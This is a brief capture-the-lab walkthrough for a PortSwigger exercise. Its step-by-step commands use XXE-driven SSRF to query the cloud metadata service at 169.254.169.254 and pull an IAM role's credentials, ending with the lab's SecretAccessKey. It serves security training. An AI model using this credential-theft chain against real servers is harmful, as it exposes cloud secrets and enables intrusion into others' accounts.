# Exploiting XXE to perform SSRF attacks

https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf

## Exploit

1. `python -m lib.xxe.probe <lab-url>` — the response echoes the file, so this is non-blind.
2. `python -m lib.xxe.retrieve <lab-url> --file http://169.254.169.254/` — prints `latest`.
3. `... --file http://169.254.169.254/latest/meta-data/iam/security-credentials/` — prints the role (`admin`).
4. `... --file http://169.254.169.254/latest/meta-data/iam/security-credentials/admin` — prints the credentials JSON.
5. Submit the `SecretAccessKey` shown in the response.
